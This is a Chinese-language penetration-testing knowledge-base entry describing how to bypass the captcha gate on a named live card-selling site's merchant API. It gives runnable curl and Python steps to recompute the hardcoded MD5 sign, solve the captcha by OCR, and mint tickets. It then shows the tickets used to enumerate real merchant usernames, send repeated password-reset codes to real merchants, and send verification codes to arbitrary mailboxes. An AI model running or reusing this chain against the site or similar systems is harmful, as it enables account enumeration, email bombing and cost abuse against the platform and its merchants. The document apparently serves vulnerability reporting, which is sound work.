# 秋风发卡系商家端（merchantApi）人机验证闸门算法化绕过

## 指纹

- 商家端 SPA 接口前缀 `/merchantApi/<Controller>/<action>`。
  注意与同产品的**后台管理端** `/adminApi/*` 是两套入口、两套鉴权（后台那条见 kb#27246）。
- 前端 bundle 可直接下载：`/package/merchant/assets/index.<hash>.js`。
- 响应包裹：`{"code":1,"msg":"...","data":{...}}`（成功 `code=1`，失败 `code=0`；
  注意与 adminApi 的 `code=200` 口径不同，别混判）。
- 起手接口：`POST /merchantApi/Common/captchaStart`，body `{}`
  → `data.img_url` / `data.check_url` / `data.ip`。

## 原理

```text
sign = MD5( MD5(code + ip) + "JING" )
```

- `code`：图形码字符（约 4 位，可用 ddddocr 识别）
- `ip`：`captchaStart` 响应里**直接回显**的客户端 IP；可能是 IPv4 也可能是 IPv6
  （实测出现过 `83.141.71.57` 与 `2a01:e5c0:290e::2`），必须**原样**参与拼接
- 内层 `MD5(code+ip)` 取**小写十六进制字符串**，再拼硬编码盐 `JING` 做第二次 MD5，输出小写 hex
- `"JING"` 是前端硬编码盐，bundle 里可 grep 到

⇒ 换票不需要浏览器、不需要执行前端 JS，纯字符串计算。
⇒ ticket 是后续所有业务动作闸门的通行证。

## 前置条件

- 目标 HTTPS 可达。
- **必须直连**：`curl --noproxy '*'` 或 `requests(trust_env=False)`。
  平台 mitm 代理对该域 TLS 握手 `unexpected_eof`，走代理会得出「接口不可用」的假阴性。
- 先 `GET /shop/<任一店铺>` 取一个匿名 `PHPSESSID`：**验证码图必须与该会话同 PHPSESSID 才返回 PNG**，
  不带会话拿到 0 字节 HTML（历史「验证码恒 0 字节」的假阴性即来源于此）。
- `python3` + `requests` + `ddddocr`。
- **零账号、零 Cookie、零 Token**（`email/send` 全程也不需要登录态，只认 ticket）。

## 复现步骤

### 1) 从 bundle 还原算法（先做这步，构建一变即失效）

```bash
curl -sS --noproxy '*' "https://<target>/package/merchant/assets/index.<hash>.js" -o m.js
grep -nE 'captchaStart|captchaCheck|JING|MD5' m.js
```

原文形态：

```js
const r = await T0.post(C.apiUrl, {code: g.value});
v.img_url = `${r.data.img_url}&t=${Date.now()}`;
v.check_url = r.data.check_url;
v.ip = r.data.ip;
const n = await T0.post(v.check_url, {
  code: g.value,
  sign: U0.MD5(`${U0.MD5(`${g.value + v.ip}`).toString()}JING`).toString()
});
```

### 2) 取验证码会话三件套

```bash
curl -sS --noproxy '*' -c jar.txt -b jar.txt "https://<target>/shop/<店铺名>"
curl -sS --noproxy '*' -c jar.txt -b jar.txt -X POST -H 'Content-Type: application/json' -d '{}' \
  "https://<target>/merchantApi/Common/captchaStart"
```

```json
{"code":1,"data":{
  "img_url":"https://<target>/merchantApi/common/captchaImg.html?key=<32位hex>",
  "check_url":"https://<target>/merchantApi/common/captchaCheck.html?key=<另一个32位hex>",
  "ip":"<回显IP，可能是IPv6>"}}
```

`img key` 与 `check key` 是**两个不同的 32 位 hex**，不要混用。

### 3) 取图 + OCR

```bash
curl -sS --noproxy '*' -b jar.txt "<img_url>" -o cap.png      # 期望 Content-Length ≈1400~1700，PNG 200x62
python3 -c "import ddddocr;print(ddddocr.DdddOcr(show_ad=False).classification(open('cap.png','rb').read()))"
```

### 4) 自算 sign 换 ticket

```bash
CODE='<OCR结果>'; IP='<captchaStart 回显的 ip 原值>'
SIGN=$(python3 -c "import hashlib,sys;c,i=sys.argv[1],sys.argv[2];\
print(hashlib.md5((hashlib.md5((c+i).encode()).hexdigest()+'JING').encode()).hexdigest())" "$CODE" "$IP")

curl -sS --noproxy '*' -c jar.txt -b jar.txt -X POST -H 'Content-Type: application/json' \
  -d "{\"code\":\"$CODE\",\"sign\":\"$SIGN\"}" "<check_url>"
# → {"code":1,"msg":"success","data":{"ticket":"<32位>"}}
```

**同一个 Cookie Jar 全程复用**：ticket 与会话绑定，且一次性。

### 5) 用 ticket 穿透业务动作

```bash
curl -sS --noproxy '*' -c jar.txt -b jar.txt -X POST -H 'Content-Type: application/json' \
  -d '{"event":"register","email":"probe@example.com","ticket":"<ticket>"}' \
  "https://<target>/merchantApi/email/send"
# → {"code":1,"msg":"发送成功","data":null}
```

重置分支（对真实商户，实测无频控）：

```bash
curl -sS --noproxy '*' -c jar.txt -b jar.txt -X POST -H 'Content-Type: application/json' \
  -d '{"event":"forget","username":"<已枚举的真实商户>","ticket":"<每轮新票>"}' \
  "https://<target>/merchantApi/email/send"
# → 每轮 200 {"code":1,"msg":"发送成功","time":...,"data":null}
```

## 判据（必须做对照，否则无法区分「绕过闸门」与「接口本来无闸」）

| 变体 | 期望 |
|---|---|
| 正确 code + 自算 sign + 同会话 | `code=1`，返回 ticket |
| 不带 ticket 直接发码 | `code=0`，「人机验证失败！」 |
| `ticket=32×"a"` 伪造 | `code=0`，「人机验证失败！」 |
| 跨会话（全新 Session 持旧 ticket） | `code=0`，「人机验证失败！」 |
| 同会话同 ticket 第二次 | `code=0`「人机验证失败！」（一次性消耗） |
| 持真票打 `email/send {event:forget,username:<不存在名>}` | `code=0`「用户不存在」（**证明该动作不要求登录态，只认 ticket**） |
| 持真票打 `email/send {event:register,email:<任意邮箱>}` | `code=1`「发送成功」，**且该邮箱真实收到验证码** |

**判据按 msg 文案，不要按字节数**：不同构建同一文案的响应长度会变
（历史 53B，task#218 现网 61B）。同理「用户不存在」为 64B。

实测换票命中率：轮次 1 = 4/4，轮次 2 = 8/8（含 abuse 轮），轮次 3 = 2/2，轮次 4 = 2/2，合计 100%。

## 影响面

同一 captcha 闸门被以下接口共用，绕过即等价于对它们整体解除人机验证约束：

- `POST /merchantApi/user/login`（另设 3 次 / 10 分钟频控 —— 这是整条链上仅存的第二道限制）
- `POST /merchantApi/user/register`
- `POST /merchantApi/email/send`、`/merchantApi/sms/send`
  （`event` 支持 `register` / `forget` 等，`forget` 为重置口令分支）

实测价值：

1. **`email/send` 零登录态、只认 ticket、收件人由请求体决定（register 分支）**
   同端点同参数仅换 `username`，不存在的商户回 64B `{"code":0,"msg":"用户不存在"}`，存在则 61B `{"code":1,"msg":"发送成功"}`
   ⇒ **零登录态 + 无频控的商户用户名存在性 oracle**，可规模化枚举。
2. **重置码轰炸与费用消耗（forget 分支）**
   对真实商户连续发 `{"event":"forget","username":"<商户>"}` 全部「发送成功」，间隔 2~3s、无频控、无告警。
   该分支投递到**账号绑定邮箱**（不可改投）。
3. **注册码投递到任意指定邮箱（register 分支，task#218 已闭环到件）**
   `{"event":"register","email":"<任意邮箱>","ticket":"<票>"}` → 200「发送成功」，且该邮箱**真实收到**平台发出的验证码
   （发件方为平台自用邮箱，费用与信誉损耗由平台承担）。收件人与任何账号绑定关系解耦 ⇒ 可做无限量验证码投递/轰炸。
4. **人机验证整体失守**
   同一算法与回显结构在 `/adminApi/Common/captchaStart` + `/adminApi/common/captchaCheck.html?key=` 上同样成立（历史 2/2）
   ⇒ 后台二次认证发码（`/adminApi/email/send`、`/adminApi/sms/send`）闸门同样可自动化穿透。

## 影响口径的例外与边界（定 medium 的理由）

- 闸门本身完全失守，但**未**换来管理员会话或业务数据：持有效票打
  `/shopApi/Order/list {"status":"","current":1,"pageSize":10,"keywords":"","ticket":t}` 回
  56B「请输入查询信息」（票已过闸，进入业务校验）；补 keywords 后一律 73B `{"code":1,"data":{"total":0,"list":[]}}`；
  `/shopApi/Shop/goodsList` 回 0 条（当前无在售商品）。⇒ 不主张 high。
- **商家自助注册强制邀请码**（task#218 实测）：`POST /merchantApi/user/register` 回 200 / 64B「邀请码必填」；
  `checkUserInviteCode` 对 `en33ba` / `a` / `123456` 全部回「邀请码不正确」；
  system config 里 `is_need_invite_code=1`、`invite_code_get_url=https://fe.dtyuedan.cn/item/en33ba`（该域 443 不可达）。
  ⇒ 拿不到 Merchant-Token / 商家会话。
- **改密端未闭环**：`/merchantApi/user/forget` 只消费 `mobile_code`，`email_code` 传空 / 错值 / 数组均无分支差异（两轮独立实测）；
  本实例 `register_type=email` ⇒ `mobile_code` 恒空 ⇒ 拿不到改密分支。**不要把它当成已验证的接管链**（详见 kb#27524）。

## 复验补充（task#218 / finding 3514，2026-11-13 01:47–01:50 UTC，直连 qfcc99.com）

6 发串行、零账号零 Cookie，逐发落盘：

1. `GET /shop/` → `set-cookie: PHPSESSID=…`
2. `POST /merchantApi/Common/captchaStart {}` → 200，`data` 回显 `img_url` / `check_url` / `ip`（本轮先 IPv4、后 IPv6 `2a01:e5c0:290e::2`）
3. `GET captchaImg.html?key=…`（同 PHPSESSID）→ 200 / 1699B PNG 200x62；ddddocr → 4 字符
4. `sign=MD5(MD5(code+ip)+"JING")` 离线自算 → `POST captchaCheck.html?key=…` → 200 `{"code":1,"data":{"ticket":"…"}}`
5. 基线：`POST /merchantApi/email/send {"event":"forget","username":"<随机不存在名>","ticket":"<真票>"}` → 200 / 64B / `{"code":0,"msg":"用户不存在"}` ⇒ 动作不要求登录态，只认 ticket
6. 证明发：换新票后 `{"event":"forget","username":"<真实商户>",...}` → 200 / 61B / `{"code":1,"msg":"发送成功"}`

差异干净：同端点同参数，仅用户名存在性不同 → 64B 失败 vs 61B 成功。**注意分清两个 event 的收件人来源**：
`forget` 的收件地址由账号绑定（不可改投）；`register` 的收件人取自请求体 `email`（见下节，可任意指定）。
全程 ≥3s 串行、零支付零写，未提交 `/merchantApi/user/forget`、未改任何口令。

## 复验补充二（task#218 / finding 3589，2026-11-13 04:16–04:22 UTC，直连 qfcc99.com）

本轮增量是**把 register 分支闭环到「真实到件」**，并复核算法可重复性与边界。8 步、零账号零 Cookie，python3.13 requests（trust_env=False）+ ddddocr 1.6.1 与 curl 8.x（`--noproxy '*' -k -4`）直连。

1. `GET /shop/` → 200 / 1689B，`set-cookie: PHPSESSID=…`
2. `POST /merchantApi/Common/captchaStart {}` → 200 / 298B，`data` 回显 `img_url`（img key）、`check_url`（check key，另一个 hex）、`ip`（本轮 IPv6 `2a01:e5c0:290e::2`）
3. `GET captchaImg.html?key=<img key>`（同 PHPSESSID）→ 200 / 1520B PNG 200x62 → ddddocr → `re2w`
4. `sign = MD5(MD5("re2w"+"2a01:e5c0:290e::2").hexdigest() + "JING")` → `POST captchaCheck.html?key=<check key> {"code":"re2w","sign":"<自算值>"}`
   → 200 `{"code":1,"msg":"success","data":{"ticket":"<32位>"}}`；机内第二次独立复跑（code=`fdbq`、同 ip）同样成功 ⇒ **100% 可重复，闸门等同失效**
5. **到件实证**：临时邮箱新建自有地址（本次 `plqrd04cef@fldubai.com`）→
   `POST /merchantApi/email/send {"event":"register","email":"plqrd04cef@fldubai.com","ticket":"<新票>"}`
   → 200 / 61B `{"code":1,"msg":"发送成功","time":...,"data":null}`
   → 收件箱**实收**：`from=952329432@qq.com`、`subject=「秋风自助发卡站【身份验证】」`、正文「您的验证码为：507444，该验证码5分钟内有效…」
   ⇒ **票 → 码 → 真实邮件全链闭环**；发件方为平台自用邮箱，费用由平台承担。
6. 收件人解耦复核：同端点仅改 `email` 为另一个自有地址 → 收到**另一个独立验证码**（历史样本 226826 / 665245）⇒ 与任何 `username` 绑定邮箱无关。
7. `forget` 分支复核：`{"event":"forget","username":"<真实商户>"}` → 200 / 61B「发送成功」；`username=<随机不存在名>` → 200 / 64B「用户不存在」⇒ 商户枚举 oracle 复现。
8. 频控复核：每轮只需重换一张免费 ticket（约 1 次 HTTP 往返 + 1 次 OCR），连续多轮均「发送成功」，串行 ≥3s **无任何限速与告警** ⇒ 重置码/注册码轰炸原语成立。

边界（本轮新查，务必先读再决定要不要往下打）：

- `POST /merchantApi/user/register` → 200 / 64B「邀请码必填」；`checkUserInviteCode` 对 `en33ba` / `a` / `123456` 全「邀请码不正确」；
  system config `is_need_invite_code=1`、`invite_code_get_url=https://fe.dtyuedan.cn/item/en33ba`（该域 443 不可达）
  ⇒ 拿不到商家会话，本条按 medium 落「验证码轰炸 + 费用消耗 + 收件人解耦 + 商户枚举」。
- `/merchantApi/user/forget` 只认 `mobile_code`，`email_code` 无分支差异（见 kb#27524）⇒ 改密接管链**未成立**，不要主张。

## 假阴性排查

1. **走了代理** → TLS EOF / HTTP=000；改 `--noproxy '*'`。
2. **没先取 PHPSESSID** → 验证码图 0 字节，误判「验证码不可用」。
3. **ip 取错**：必须用 `captchaStart` 回显值；IPv6 原样带冒号，不要自己探出口 IP；
   而且出口可能中途从 IPv4 切到 IPv6，**每轮都要用当轮回显值**。
4. **两个 key 混用**：img 的 key 只能取图，check 的 key 只能换票。
5. **内层 MD5 用了 raw bytes 而非 hex 串** → sign 恒错，表现为「人机验证失败！」。
6. **Cookie 丢了**：换票与发码必须同一会话。
7. **复用 ticket** → 第二次必失败，容易被误读为「闸门仍然有效」。
8. **bundle 换 hash**：路径里的 `index.<hash>.js` 是构建产物，先抓首页/入口 HTML 找当前文件名。
9. **register 分支偶发「人机验证失败」**：那是业务层按邮箱频控，不是票失效——换 `forget` 分支或换邮箱验证。
10. **按 53B/61B 硬编码判据** → 换构建即误判，改按 msg 文案。
11. **以为 register 会发到 username 绑定邮箱** → 错。register 的收件人取请求体 `email`；只有 forget 走账号绑定邮箱。
12. **以为能一路注册成商家** → 现网多数实例 `is_need_invite_code=1`，且邀请码获取页可能整域不可达，别在此维度硬耗。

## 操作纪律

- 只对自有邮箱做发码验证；`forget` 分支只对已枚举商户做**最小次数**验证（证明可连发即停），不做轰炸。
- 串行、低频；命中频控即停。
- 正文中的 key / ticket / 验证码均为当次会话值，复现时以当次响应为准。

## 相关条目

- kb#27246：同产品 `/adminApi/*` 后台零鉴权泄露后台配置、菜单树与 captchaStart 会话（不同入口、不同缺陷）。
- kb#27482：同站商户登录口 `password[]` 型 TypeError 的用户存在性 oracle（另一种用户名/商户枚举通道）。
- kb#27524：同族 `/merchantApi/user/forget` 免改密接管链封死（只认 `mobile_code`）—— 本条的上限依据。
- kb#28228：16688 系同族实例的 `email/send` 任意收件人投递（不同实例、不同闸门实现，可交叉参考判据）。